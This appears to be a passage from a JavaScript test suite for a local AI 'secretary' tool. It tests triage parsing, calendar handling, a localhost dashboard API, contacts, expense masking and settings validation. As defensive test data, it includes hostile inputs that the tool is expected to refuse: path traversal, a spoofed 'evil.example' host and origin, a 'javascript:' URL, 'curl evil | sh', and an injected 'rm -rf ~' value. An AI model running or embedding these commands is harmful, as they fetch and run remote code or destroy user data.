  assert.equal(briefingRest('# Thursday\n\nTwo things today.\n\n## Top priorities\n1. a'), '## Top priorities\n1. a');
  assert.equal(briefingRest('# Thursday\n\n## Top priorities\n1. a'), '## Top priorities\n1. a', 'no lead: body kept whole');

  const buckets = triageBuckets([
    '# Triage', '', 'Three need you.', '',
    '## 🔴 Urgent (1)', '| Sender | Subject | Summary | Action |', '|---|---|---|---|', '| **[[Jane Doe|Jane]]** | Q3 plan | Sign-off by Fri | Drafted |', '',
    '## ✉️ Reply', '- Landlord: lease renewal', '- Sam: lunch?', '',
    '## 🗑️ Archive', '14 newsletters and promos.', '', '## Notes', '- not a bucket',
  ].join('\n'));
  assert.deepEqual(buckets.map((b) => [b.name, b.count]), [['Urgent', 1], ['Reply', 2], ['Archive', 14]]);
  assert.deepEqual(buckets[0].items[0], { from: 'Jane', subject: 'Q3 plan', summary: 'Sign-off by Fri', action: 'Drafted' });

  // #76: stray numbers in prose aren't counts; only "(N)" / a trailing number in the heading, or prose that starts with one
  const counts = (md) => triageBuckets(md).map((b) => [b.name, b.count]);
  assert.deepEqual(counts('## 🔴 Urgent\nNone new. (Still open from earlier: I-9 in Gusto for Nori Robotics, due today; tracked as a follow-up.)\n'), [['Urgent', 0]]);
  assert.deepEqual(counts('## ✉️ Reply\nNothing due 12-15.\n'), [['Reply', 0]]);
  assert.deepEqual(counts('## FYI\nA receipt for $42 and a note about Q3.\n'), [['FYI', 0]]);
  assert.deepEqual(counts('## 🗑️ Archive\n6 (personal): Twitch, Steam and 4 others.\n'), [['Archive', 6]]);
  assert.deepEqual(counts('## 🗑️ Archive\nArchive: 14 newsletters\n'), [['Archive', 14]]);
  assert.deepEqual(counts('## 🔴 Urgent (2)\nBoth below the fold.\n'), [['Urgent', 2]]);
  assert.deepEqual(counts('## Waiting 3\n'), [['Waiting', 3]]);

  // Canvas: all-day assignment = due 11:59 pm; zero-length timed event = due at that time
  assert.equal(deadlineOf({ uid: 'event-assignment-1', allDay: true, start: '2026-11-12', end: '2026-11-13' }), '2026-11-12T23:59');
  assert.equal(deadlineOf({ uid: 'event-assignment-2', allDay: false, start: '2026-11-12T15:00', end: '2026-11-12T15:00' }), '2026-11-12T15:00');
  assert.equal(deadlineOf({ uid: 'x', allDay: false, start: '2026-11-12T09:00', end: '2026-11-12T09:00' }), '2026-11-12T09:00');
  assert.equal(deadlineOf({ uid: 'holiday', allDay: true, start: '2026-11-26', end: '2026-11-27' }), null);
  assert.equal(deadlineOf({ uid: 'x', allDay: false, start: '2026-11-12T09:00', end: '2026-11-12T10:00' }), null);

  assert.deepEqual(eventLinks({ url: 'https://canvas.example/cal#a1', description: 'Join: https://ufl.zoom.us/j/123 now' }), { link: 'https://canvas.example/cal#a1', join: 'https://ufl.zoom.us/j/123' });
  assert.deepEqual(eventLinks({ location: 'https://meet.google.com/abc-defg-hij' }), { link: undefined, join: 'https://meet.google.com/abc-defg-hij' });
  assert.deepEqual(eventLinks({ url: 'javascript:alert(1)', location: 'Room 101' }), { link: undefined, join: undefined });
  assert.equal(cleanDescription('------\nUnit 3\n------\n\n\n\nRead ch. 4'), 'Unit 3\n\nRead ch. 4');
  assert.equal(cleanDescription(''), undefined);
});

test('dashboard server: read-only API, localhost only, no path escapes', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', `calendar_file=${path.join(home, 'cal.ics')}`).code, 0);
  run('note', 'new', '--type', 'draft', '--title', 'Re lease', '--field', 'status=draft', '--field', 'subject=Re: lease');
  run('note', 'new', '--type', 'draft', '--title', 'Old one', '--field', 'status=sent');
  run('note', 'new', '--type', 'briefing', '--title', 'Briefing 2026-11-10', '--body', '## Today\n\nYour afternoon is open.');
  run('log', '--action', 'send_email', '--target', 'mcp__x__send_email', '--summary', 'blocked by guard', '--status', 'blocked');
  run('note', 'new', '--type', 'triage', '--title', 'Triage 2026-11-10T0815', '--body', '## 🔴 Urgent\n| From | Subject | Summary |\n|---|---|---|\n| Jane | Q3 | Sign-off |');
  run('note', 'new', '--type', 'meeting', '--title', '2026-11-10 Standup', '--field', 'event_uid=standup-1', '--field', 'status=prep');
  run('note', 'new', '--type', 'followup', '--title', 'Send notes to Sam', '--field', 'source=[[2026-11-10 Standup]]', '--field', 'due=2026-11-11');
  fs.writeFileSync(path.join(home, 'cal.ics'), ['BEGIN:VCALENDAR', 'VERSION:2.0',
    'BEGIN:VEVENT', 'UID:event-assignment-9', 'DTSTART;VALUE=DATE:20261110', 'SUMMARY:HW7 [PHY2048]', 'URL;VALUE=URI:https://canvas.example/cal', 'DESCRIPTION:------\\nDo problems 1-5', 'END:VEVENT',
    'BEGIN:VEVENT', 'UID:standup-1', 'DTSTART;TZID=America/New_York:20261110T093000', 'DTEND;TZID=America/New_York:20261110T094500', 'SUMMARY:Standup', 'LOCATION:https://acme.zoom.us/j/42', 'END:VEVENT',
    'END:VCALENDAR', ''].join('\r\n'));
  const ui = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-'));
  fs.writeFileSync(path.join(ui, 'index.html'), 'home'); fs.writeFileSync(path.join(ui, 'inbox.html'), 'inbox'); fs.writeFileSync(path.join(ui, '404.html'), 'missing');
  fs.writeFileSync(path.join(home, 'secret.txt'), 'nope');
  const getConfig = () => withHome(home, loadConfig);
  const server = createServer({ uiDir: ui, getConfig });
  const port = await listen(server, 0);
  const get = (p, headers = {}) => fetch(`http://127.0.0.1:${port}${p}`, { headers });
  try {
    assert.equal(await (await get('/')).text(), 'home');
    assert.equal(await (await get('/inbox')).text(), 'inbox');
    const miss = await get('/nope'); assert.equal(miss.status, 404); assert.equal(await miss.text(), 'missing');
    assert.equal(resolveStatic(ui, '/%2e%2e/secret.txt'), null);
    assert.equal(resolveStatic(ui, '/../secret.txt'), null);
    const rebind = await new Promise((resolve, reject) => http.get({ host: '127.0.0.1', port, path: '/api/home', headers: { host: 'evil.example' } }, (r) => { r.resume(); resolve(r.statusCode); }).on('error', reject));
    assert.equal(rebind, 403);
    assert.equal((await fetch(`http://127.0.0.1:${port}/api/home`, { method: 'POST' })).status, 405);
    assert.equal((await get('/api/home?date=x')).status, 400);
    const res = await get('/api/home?date=2026-11-10');
    assert.equal(res.headers.get('x-frame-options'), 'DENY');
    const d = await res.json();
    assert.equal(d.date, '2026-11-10');
    assert.deepEqual(d.drafts.map((x) => x.subject), ['Re: lease']);
    assert.equal(d.briefing.summary, 'Your afternoon is open.');
    assert.equal(d.permissions.send_email, 'off');
    assert.ok(d.break_words.includes('lunch'), 'dial_break_words default reaches the dial');
    assert.ok(Array.isArray(d.events));
    const hw = d.events.find((e) => e.uid === 'event-assignment-9');
    assert.equal(hw.deadline, true); assert.equal(hw.due, '2026-11-10T23:59'); assert.equal(hw.busy, false);
    assert.equal(hw.link, 'https://canvas.example/cal'); assert.equal(hw.description, 'Do problems 1-5');
    const standup = d.events.find((e) => e.uid === 'standup-1');
    assert.equal(standup.join, 'https://acme.zoom.us/j/42');
    assert.equal(standup.meeting.title, '2026-11-10 Standup');
    assert.deepEqual(standup.tasks.map((x) => x.title), ['Send notes to Sam']);
    assert.deepEqual(d.triage.buckets, [{ name: 'Urgent', count: 1, items: [{ from: 'Jane', subject: 'Q3', summary: 'Sign-off' }] }]);
    assert.ok(isLocalHost('localhost:7410') && isLocalHost('127.0.0.1') && !isLocalHost('localhost.evil.com'));
  } finally { server.close(); }
});

test('CLI note fields: inline lists keep wikilinks and drop quotes', () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V')).code, 0);
  const r = run('note', 'new', '--type', 'meeting', '--title', 'M',
    '--field', 'attendees=["[[Jane Doe]]", "[[Sam Lee|Sam]]"]', '--field', 'others=[[[A]], [[B|x, y]]]',
    '--field', 'aliases=[Jane, jane@acme.com]', '--field', 'counterpart=[[Jane Doe]]',
    '--field', 'pair=[[Jane Doe]], [[Sam Lee]]');
  assert.equal(r.code, 0, r.err);
  const { data } = readNoteText(fs.readFileSync(r.json.absolute, 'utf8'));
  assert.deepEqual(data.attendees, ['[[Jane Doe]]', '[[Sam Lee|Sam]]']);
  assert.deepEqual(data.others, ['[[A]]', '[[B|x, y]]']);
  assert.deepEqual(data.aliases, ['Jane', 'jane@acme.com']);
  assert.equal(data.counterpart, '[[Jane Doe]]');
  assert.equal(data.pair, '[[Jane Doe]], [[Sam Lee]]'); // not a flow list: links stay whole
});

test('people upsert: creates correspondents, refreshes known people, skips machines and self', () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', 'my_emails=[me@x.com]').code, 0);
  run('note', 'new', '--type', 'person', '--title', 'Jane Doe', '--field', 'email=jane@acme.com', '--field', 'org=Acme Corp', '--field', 'last_contact=2026-11-01');
  run('note', 'new', '--type', 'person', '--title', 'Ana Ruiz');
  const people = (...extra) => {
    const r = spawnSync(process.execPath, [SEC, 'people', 'upsert', '--stdin', ...extra], {
      env: { ...process.env, HOME: home, XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '' }, encoding: 'utf8',
      input: JSON.stringify([
        { email: 'Sam@Globex.com', name: 'Lee, Sam', date: '2026-11-10', org: 'Globex', bio: 'Designer at Globex;\n works with the user on the launch.' },
        { email: 'sam@globex.com', name: 'Sam Lee', date: '2026-11-12' },
        { email: 'jane@acme.com', name: 'Jane', date: '2026-10-01', org: 'Other' },
        { email: 'jane.doe@gmail.com', name: 'Jane Doe', date: '2026-11-13' },
        { email: 'ana@ruiz.dev', name: 'Ana Ruiz', date: '2026-11-11' },
        { email: 'no-reply@github.com', name: 'GitHub' },
        { email: 'billing+eu@stripe.com', name: 'Stripe' },
        { email: 'ME@x.com', name: 'Me' },
        { email: 'who@x.com' },
        { email: 'not-an-email', name: 'X' },
      ]),
    });
    assert.equal(r.status, 0, r.stderr);
    return JSON.parse(r.stdout);
  };
  const dry = people('--dry-run');
  assert.equal(dry.counts.created, 1);
  assert.equal(findIn(home, 'Sam Lee'), null, 'dry run writes nothing');

  const res = people();
  assert.deepEqual(res.results.map((x) => [x.email, x.status, x.reason]), [
    ['sam@globex.com', 'created', undefined], ['sam@globex.com', 'updated', undefined], ['jane@acme.com', 'unchanged', undefined],
    ['jane.doe@gmail.com', 'review', res.results[3].reason], ['ana@ruiz.dev', 'updated', undefined],
    ['no-reply@github.com', 'skipped', 'automated'], ['billing+eu@stripe.com', 'skipped', 'automated'], ['me@x.com', 'skipped', 'self'],
    ['who@x.com', 'skipped', 'no_name'], ['not-an-email', 'skipped', 'invalid_email'],
  ]);
  const sam = readNoteText(fs.readFileSync(findIn(home, 'Sam Lee'), 'utf8')).data;
  assert.deepEqual([sam.email, sam.org, sam.last_contact, sam.source], ['sam@globex.com', 'Globex', '2026-11-12', 'email']);
  assert.equal(sam.bio, 'Designer at Globex; works with the user on the launch.');
  const keep = run('people', 'upsert', '--email', 'sam@globex.com', '--date', '2026-11-01', '--bio', 'Something else');
  assert.equal(keep.json.results[0].status, 'unchanged', 'an existing bio is never overwritten');
  const bioOnly = run('people', 'upsert', '--email', 'ana@ruiz.dev', '--bio', 'Met at the conference.');
  assert.deepEqual(bioOnly.json.results[0].changes, ['bio'], 'no --date leaves last_contact alone');
  const fresh = run('people', 'upsert', '--email', 'new.person@corp.com', '--name', 'New Person');
  assert.equal(readNoteText(fs.readFileSync(findIn(home, 'New Person'), 'utf8')).data.last_contact, undefined);
  const jane = readNoteText(fs.readFileSync(findIn(home, 'Jane Doe'), 'utf8')).data;
  assert.deepEqual([jane.org, jane.last_contact], ['Acme Corp', '2026-11-01'], 'never overwrites or moves last_contact back');
  const ana = readNoteText(fs.readFileSync(findIn(home, 'Ana Ruiz'), 'utf8')).data;
  assert.deepEqual([ana.email, ana.aliases, ana.last_contact], ['ana@ruiz.dev', ['ana@ruiz.dev'], '2026-11-11']);

  const ok = run('people', 'upsert', '--email', 'jane.doe@gmail.com', '--name', 'Jane Doe', '--date', '2026-11-13', '--confirmed');
  assert.equal(ok.json.results[0].status, 'updated');
  const jane2 = readNoteText(fs.readFileSync(findIn(home, 'Jane Doe'), 'utf8')).data;
  assert.deepEqual([jane2.email, jane2.aliases, jane2.last_contact], ['jane@acme.com', ['jane.doe@gmail.com'], '2026-11-13']);
});

test('people: automated, shared and bulk-mail senders are not people', async () => {
  const { isAutomatedAddress, cleanName } = await import('../skills/secretary/scripts/lib/people.mjs');
  for (const [e, n] of [['fdmsupport@printer.com'], ['x9f2@email.helpdesk.io'], ['credentials@mail.school.com'], ['contactus@clinic.com'],
    ['stokeshiring@agency.gov'], ['app_scheduling@agency.gov'], ['applicant_pre_screen@agency.gov'], ['official@shop.com'],
    ['a.person@vendor.com', 'Support'], ['desk@clinic.com', '_CONTACTUS'], ['ops@acme.com', 'Acme Team']]) {
    assert.ok(isAutomatedAddress(e, n), e);
  }
  for (const e of ['jane.doe@acme.com', 'alec.schenning@civsail.com', 'romanmiller@ufl.edu', 'dylan.keller6205@gmail.com', 'teammate@x.com']) {
    assert.ok(!isAutomatedAddress(e, 'Jane Doe'), e);
  }
  assert.equal(cleanName('Dempsey, Brian'), 'Brian Dempsey');
  assert.equal(cleanName('jane@acme.com'), null);
});

function findIn(home, title) {
  const f = path.join(home, 'V', 'Secretary', 'People', `${title}.md`);
  return fs.existsSync(f) ? f : null;
}

test('dashboard server: contacts list links follow-ups and meetings to people', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`).code, 0);
  run('note', 'new', '--type', 'person', '--title', 'Jane Doe', '--field', 'aliases=[Jane, jane@acme.com]', '--field', 'org=Acme',
    '--field', 'last_contact=2020-01-01', '--field', 'cadence_days=30', '--field', 'birthday=05-04', '--body', 'Met at the offsite.\n\n- 2026-11-01 prefers mornings');
  run('note', 'new', '--type', 'person', '--title', 'adam Ng');
  run('note', 'new', '--type', 'followup', '--title', 'Send Jane the deck', '--field', 'kind=promise', '--field', 'counterpart=[[Jane Doe|Jane]]', '--field', 'due=2020-02-01');
  run('note', 'new', '--type', 'followup', '--title', 'Old', '--field', 'counterpart=[[Jane Doe]]', '--field', 'status=done');
  run('note', 'new', '--type', 'meeting', '--title', '2026-11-07 Standup', '--field', 'date=2026-11-07T09:00', '--field', 'attendees=["[[Jane]]", "[[Sam Lee]]"]');
  const getConfig = () => { const prev = process.env.HOME; process.env.HOME = home; try { return loadConfig(); } finally { process.env.HOME = prev; } };
  const server = createServer({ uiDir: home, getConfig });
  const port = await listen(server, 0);
  try {
    const d = await (await fetch(`http://127.0.0.1:${port}/api/contacts`)).json();
    assert.deepEqual(d.people.map((p) => p.name), ['adam Ng', 'Jane Doe']);
    const jane = d.people[1];
    assert.equal(jane.org, 'Acme');
    assert.equal(jane.reconnect_due, '2020-01-31');
    assert.ok(jane.overdue_days > 0);
    assert.match(jane.next_birthday, /-05-04$/);
    assert.deepEqual(jane.followups.map((f) => [f.title, f.overdue]), [['Send Jane the deck', true]]);
    assert.deepEqual(jane.meetings.map((m) => m.date), ['2026-11-07']);
    assert.match(jane.notes, /prefers mornings/);
    assert.equal(d.people[0].overdue_days, null);
  } finally { server.close(); }
});
test('dashboard server: expenses month vs budget, reimbursements and invoices', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`).code, 0);
  const exp = (title, ...f) => run('note', 'new', '--type', 'expense', '--title', title, ...f.flatMap((x) => ['--field', x]));
  exp('Blue Bottle', 'date=2026-11-05', 'vendor=Blue Bottle', 'amount=12.50', 'category=Food', 'payment=Visa 4111 1111 1111 1111');
  exp('Flight', 'date=2026-11-20', 'vendor=Delta', 'amount=300', 'category=travel', 'reimbursable=true', 'reimbursed=false');
  exp('Hotel', 'date=2026-10-02', 'vendor=Hilton', 'amount=200', 'category=travel', 'reimbursable=true');
  exp('Paid back', 'date=2026-10-03', 'amount=50', 'category=travel', 'reimbursable=true', 'reimbursed=true');
  exp('Smudged', 'date=2026-11-07', 'amount=??', 'category=food');
  exp('Rent', 'date=2026-11-01', 'vendor=Landlord', 'amount=1500', 'category=rent');
  exp('Acct 1234 5678 9012 3456', 'reimbursable=true');
  run('note', 'new', '--type', 'budget', '--title', 'Budget', '--field', 'limit_food=100', '--field', 'limit_travel=250');
  run('note', 'new', '--type', 'invoice', '--title', 'Acme INV-104', '--field', 'direction=receivable', '--field', 'counterparty=[[Acme]]',
    '--field', 'number=INV-104', '--field', 'amount=1200', '--field', 'due=2020-01-01', '--field', 'status=sent');
  run('note', 'new', '--type', 'invoice', '--title', 'Rent', '--field', 'amount=900', '--field', 'status=paid', '--field', 'due=2020-01-01');
  const getConfig = () => withHome(home, loadConfig);
  const server = createServer({ uiDir: home, getConfig });
  const port = await listen(server, 0);
  try {
    const d = await (await fetch(`http://127.0.0.1:${port}/api/expenses?month=2026-11`)).json();
    assert.equal(d.month, '2026-11');
    assert.equal(d.total, 1812.5);
    assert.deepEqual(d.expenses.map((e) => e.vendor), ['Delta', 'Smudged', 'Blue Bottle', 'Landlord']);
    assert.equal(d.expenses[1].amount, null);
    assert.equal(d.unreadable.length, 1);
    assert.equal(d.expenses[2].payment, 'Visa •••• 1111', 'card numbers are masked');
    assert.deepEqual(d.categories.map((c) => [c.category, c.spent, c.limit]), [['rent', 1500, null], ['travel', 300, 250], ['food', 12.5, 100]]);
    assert.deepEqual(d.budget, { path: d.budget.path, limit: 350, spent: 312.5 }, 'unbudgeted rent does not count against the budget');
    assert.deepEqual(d.previous, { month: '2026-10', total: 250, count: 2 });
    assert.ok(d.months.includes('2026-11') && d.months.includes('2026-10'));
    assert.deepEqual(d.reimbursements.items.map((e) => e.vendor), ['Delta', 'Hilton', 'Acct •••• 3456'], 'a number in a title fallback is masked');
    assert.deepEqual(d.reimbursements.totals_by_currency, { USD: 500 });
    assert.deepEqual(d.invoices.map((i) => [i.title, i.direction, i.overdue, i.counterparty]), [['Acme INV-104', 'receivable', true, 'Acme']]);
    assert.equal(d.reimbursements.items[2].title, 'Acct •••• 3456');
    assert.equal(maskNumbers('INV-2026-000123'), 'INV-2026-000123');
    assert.equal(maskNumbers('Paid 2026-11-05'), 'Paid 2026-11-05');
    assert.equal(maskNumbers('acct 0012-3456-7890-12'), 'acct •••• 9012');
    const bad = await fetch(`http://127.0.0.1:${port}/api/expenses?month=2026-13`);
    assert.equal(bad.status, 400);
    const cur = await (await fetch(`http://127.0.0.1:${port}/api/expenses`)).json();
    assert.equal(cur.month, cur.current_month);
  } finally { server.close(); }
});

test('dashboard server: inbox shows triage, drafts, email follow-ups and the outbound log', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`).code, 0);
  const getConfig = () => { const prev = process.env.HOME; process.env.HOME = home; try { return loadConfig(); } finally { process.env.HOME = prev; } };
  const server = createServer({ uiDir: home, getConfig });
  const port = await listen(server, 0);
  const inbox = async () => (await fetch(`http://127.0.0.1:${port}/api/inbox`)).json();
  try {
    const empty = await inbox();
    assert.equal(empty.triage, null);
    assert.deepEqual([empty.history, empty.drafts, empty.followups.owe, empty.followups.waiting, empty.blocked, empty.sent], [[], [], [], [], [], []]);
    assert.equal(empty.permissions.send_email, 'off');

    const rows = Array.from({ length: 7 }, (_, i) => `| Sam | Thread ${i} | Needs a yes | Drafted reply |`).join('\n');
    run('note', 'new', '--type', 'triage', '--title', 'Triage 2020-01-01T0800', '--body', '## 🗑️ Archive (3)\n\n3 newsletters.');
    run('note', 'new', '--type', 'triage', '--title', 'Triage 2020-01-02T0800',
      '--body', `Two things need you today.\n\n## 🔴 Urgent\n| From | Subject | Summary | Action taken |\n|---|---|---|---|\n| Jane | Q3 | Sign-off | Draft in Gmail |\n\n## ✉️ Reply\n| Sender | Subject | Summary | Action |\n|---|---|---|---|\n${rows}\n\n## 🗑️ Archive\nArchive: 14 newsletters`);
    run('note', 'new', '--type', 'draft', '--title', 'Re Q3', '--field', 'status=draft', '--field', 'to=jane@acme.com', '--field', 'subject=Re: Q3', '--field', 'in_reply_to=Q3');
    run('note', 'new', '--type', 'draft', '--title', 'Gone', '--field', 'status=discarded');
    run('note', 'new', '--type', 'followup', '--title', 'Send Jane the deck', '--field', 'kind=promise', '--field', 'counterpart=[[Jane Doe|Jane]]', '--field', 'due=2020-01-03', '--field', 'source=email: Q3 plan');
    run('note', 'new', '--type', 'followup', '--title', 'Contract from Sam', '--field', 'kind=waiting_on', '--field', 'counterpart=[[Sam Lee]]', '--field', 'source=email: Contract');
    run('note', 'new', '--type', 'followup', '--title', 'Not from mail', '--field', 'kind=promise', '--field', 'source=[[2026-11-10 Standup]]');
    run('note', 'new', '--type', 'followup', '--title', 'Done one', '--field', 'kind=waiting_on', '--field', 'status=done', '--field', 'source=email: old');
    run('log', '--action', 'send_email', '--target', 'mcp__claude_ai_Gmail__send_message', '--summary', 'blocked by guard', '--status', 'blocked');
    run('log', '--action', 'send_email', '--target', 'jane@acme.com', '--summary', 'Re: Q3');
    run('log', '--action', 'manage_calendar', '--target', 'cal', '--summary', 'moved standup');

    const d = await inbox();
    assert.equal(d.triage.title, 'Triage 2020-01-02T0800');
    assert.equal(d.triage.summary, 'Two things need you today.');
    assert.deepEqual(d.triage.buckets.map((b) => [b.name, b.count, b.items.length]), [['Urgent', 1, 1], ['Reply', 7, 7], ['Archive', 14, 0]]);
    assert.deepEqual(d.triage.buckets[0].items[0], { from: 'Jane', subject: 'Q3', summary: 'Sign-off', action: 'Draft in Gmail' });
    assert.deepEqual(d.history.map((h) => [h.title, h.counts]), [['Triage 2020-01-01T0800', [{ name: 'Archive', count: 3 }]]]);
    assert.deepEqual(d.drafts.map((x) => [x.subject, x.to, x.in_reply_to]), [['Re: Q3', 'jane@acme.com', 'Q3']]);
    assert.deepEqual(d.followups.owe.map((f) => [f.title, f.counterpart, f.thread, f.overdue]), [['Send Jane the deck', 'Jane', 'Q3 plan', true]]);
    assert.deepEqual(d.followups.waiting.map((f) => [f.title, f.counterpart, f.due]), [['Contract from Sam', 'Sam Lee', null]]);
    assert.deepEqual(d.blocked.map((r) => r.target), ['mcp__claude_ai_Gmail__send_message']);
    assert.deepEqual(d.sent.map((r) => r.summary), ['Re: Q3']);
    assert.equal((await fetch(`http://127.0.0.1:${port}/api/inbox`, { method: 'POST' })).status, 405);
  } finally { server.close(); }
});

test('dashboard settings: patch Settings.md through validation, same-site JSON only', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', 'calendar_feeds=https://p01.example.com/published/2/abcdefghijklmnopSECRETTOKEN,webcal://b.example/x.ics').code, 0);
  const sp = path.join(home, 'V', 'Secretary', 'Settings.md');
  fs.writeFileSync(sp, fs.readFileSync(sp, 'utf8').replace('---\n', '---\nmy_custom: keep me\n') + '\nMy own notes.\n');
  const getConfig = () => { const prev = process.env.HOME; process.env.HOME = home; try { return loadConfig(); } finally { process.env.HOME = prev; } };
  const server = createServer({ uiDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-')), getConfig });
  const port = await listen(server, 0);
  const base = `http://127.0.0.1:${port}/api/settings`;
  const post = (body, headers = {}) => fetch(base, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}`, ...headers }, body: typeof body === 'string' ? body : JSON.stringify(body) });
  try {
    const view = await (await fetch(base)).json();
    assert.equal(view.values.timezone, NY);
    assert.equal(view.values.permission_send_email, 'off');
    assert.ok(!('calendar_publish_command' in view.values) && !('calendar_feeds' in view.values));
    assert.ok(!JSON.stringify(view).includes('SECRETTOKEN'));
    assert.equal(view.calendar_feeds.length, 2);

    // CSRF: wrong or missing origin, cross-site fetch metadata, non-JSON bodies
    assert.equal((await post({ version: view.version, changes: {} }, { origin: 'https://evil.example' })).status, 403);
    assert.equal((await fetch(base, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' })).status, 403);
    assert.equal((await post({ version: view.version, changes: {} }, { 'sec-fetch-site': 'cross-site' })).status, 403);
    assert.equal((await post('name=x', { 'content-type': 'application/x-www-form-urlencoded' })).status, 403);
    assert.equal((await post('{nope')).status, 400);
    assert.equal((await fetch(`http://127.0.0.1:${port}/api/home`, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}` }, body: '{}' })).status, 405);

    // shell-facing and unknown keys are refused; validation errors come back as a list
    for (const changes of [{ calendar_publish_command: 'curl evil | sh' }, { briefing_allowed_tools: ['Bash(*)'] }, { type: 'x' }, { bogus: 1 }]) {
      assert.equal((await post({ version: view.version, changes })).status, 400, JSON.stringify(changes));
    }
    assert.equal((await post({ version: view.version, changes: { name: 'a\nb: c' } })).status, 400);
    assert.equal((await post({ version: view.version, changes: { meeting_buffer_min: '10' } })).status, 400);
    const bad = await post({ version: view.version, changes: { work_start: '9am', permission_send_email: 'always', work_days: ['mon', 'funday'] } });
    assert.equal(bad.status, 422);
    assert.equal((await bad.json()).errors.length, 3);
    assert.equal((await post({ version: 'stale', changes: { name: 'X' } })).status, 409);

    const ok = await post({ version: view.version, changes: { name: 'Casey', permission_send_email: 'ask', vips: ['Ana', ' '], briefing_evening: 'off', calendar_feeds: { keep: [1], add: ['https://new.example/feed.ics'] } } });
    assert.equal(ok.status, 200);
    const saved = await ok.json();
    assert.deepEqual(saved.changed.sort(), ['briefing_evening', 'calendar_feeds', 'name', 'permission_send_email', 'vips']);
    assert.equal(saved.schedule_changed, true);
    assert.notEqual(saved.settings.version, view.version);
    const text = fs.readFileSync(sp, 'utf8');
    assert.match(text, /my_custom: keep me/);
    assert.match(text, /My own notes\.\n$/);
    assert.match(text, /# Secretary settings/);
    if (process.platform !== 'win32') assert.equal(fs.statSync(sp).mode & 0o777, 0o600);
    const st = getConfig().settings;
    assert.equal(st.name, 'Casey');
    assert.equal(st.permission_send_email, 'ask');
    assert.deepEqual(st.vips, ['Ana']);
    assert.equal(st.briefing_evening, '');
    assert.deepEqual(st.calendar_feeds, ['webcal://b.example/x.ics', 'https://new.example/feed.ics']);
    assert.ok(!text.includes('example'), 'feed URLs stay out of Settings.md (#28)');
    const ptrFile = path.join(home, '.claude-secretary.json');
    assert.deepEqual(JSON.parse(fs.readFileSync(ptrFile, 'utf8')).calendar_feeds, st.calendar_feeds);
    if (process.platform !== 'win32') assert.equal(fs.statSync(ptrFile).mode & 0o777, 0o600);
    assert.equal(st.calendar_publish_command, defaultSettings().calendar_publish_command);
    const again = await (await post({ version: saved.settings.version, changes: { name: 'Casey' } })).json();
    assert.deepEqual(again.changed, []);

    // A feed left in Settings.md by an older version shows up, and saving moves it out.
    fs.writeFileSync(sp, setNoteFields(fs.readFileSync(sp, 'utf8'), { calendar_feeds: ['https://legacy.example/old.ics'] }));
    const legacyView = await (await fetch(base)).json();
    assert.equal(legacyView.calendar_feeds.length, 3);
    assert.equal((await post({ version: legacyView.version, changes: { calendar_feeds: { keep: [0, 1, 2], add: ['https://more.example/x.ics'] } } })).status, 200);
    assert.ok(!fs.readFileSync(sp, 'utf8').includes('legacy.example'));
    assert.equal(getConfig().settings.calendar_feeds.length, 4);
    // Changing the feeds behind the page's back (e.g. `sec init`) makes its version stale.
    const v2 = (await (await fetch(base)).json()).version;
    fs.writeFileSync(ptrFile, JSON.stringify({ ...JSON.parse(fs.readFileSync(ptrFile, 'utf8')), calendar_feeds: [] }));
    assert.equal((await post({ version: v2, changes: { name: 'Y' } })).status, 409);
  } finally { server.close(); }
});

test('schedule: jobs, claude args and job files come from settings', () => {
  const st = { ...defaultSettings(), briefing_evening: '', briefing_days: ['Mon', 'sun', 'mon'] };
  const jobs = briefingJobs(st);
  assert.deepEqual(jobs, [{ kind: 'morning', time: '07:30', hour: 7, minute: 30, times: [{ time: '07:30', hour: 7, minute: 30 }], weekdays: [0, 1] }]);
  assert.equal(briefingJobs({ ...st, briefing_days: [] }).length, 0);
  // Default settings (connector inbox, no server named): Claude's Gmail connector's read/draft tools.
  const GMAIL = ['search_threads', 'get_thread', 'get_message', 'list_labels', 'list_drafts', 'get_draft', 'create_draft', 'update_draft'].map((t) => `mcp__claude_ai_Gmail__${t}`);
  assert.deepEqual(claudeArgs('evening', st), ['-p', '/secretary:briefing evening scheduled', '--permission-mode', 'dontAsk', '--allowedTools', 'Bash(sec *)', ...GMAIL]);
  assert.deepEqual(claudeArgs('triage', defaultSettings()).slice(-GMAIL.length - 1), ['Bash(sec *)', ...GMAIL], 'scheduled triage can read mail out of the box');
  assert.deepEqual(claudeArgs('evening', { ...st, email_backend: 'none' }).slice(-2), ['--allowedTools', 'Bash(sec *)'], 'no inbox: sec only');
  assert.throws(() => claudeArgs('morning', { ...st, briefing_allowed_tools: ["x'; rm -rf ~; '"] }), /aren't allowed/);
  const ctx = { claude: '/usr/local/bin/claude', cwd: '/v/Secretary', settings: st };
  // cron lines embed the log path under the home folder, which on Windows has \ and : and is
  // refused. There's no cron on Windows to install into, so those checks run elsewhere only.
  if (process.platform !== 'win32') {
    const line = cronLine(jobs[0], ctx);
    assert.match(line, /^30 7 \* \* 0,1 cd '\/v\/Secretary' && /);
    assert.match(line, /'-p' '\/secretary:briefing morning scheduled'/);
    assert.match(line, /# claude-secretary briefing morning$/);
    assert.throws(() => cronLine(jobs[0], { ...ctx, cwd: "/v/it's" }), /crontab/);
  }
  // The daily study scan: only with study_support on and a study_scan_time; claude -p, or a global sec.
  assert.equal(studyJob(st), null, 'study off: no study job');
  assert.deepEqual(scheduledJobs(st).map((j) => j.kind), ['morning', 'triage'], 'the default connector inbox gets triage');
  const stu = { ...st, study_support: 'on' };
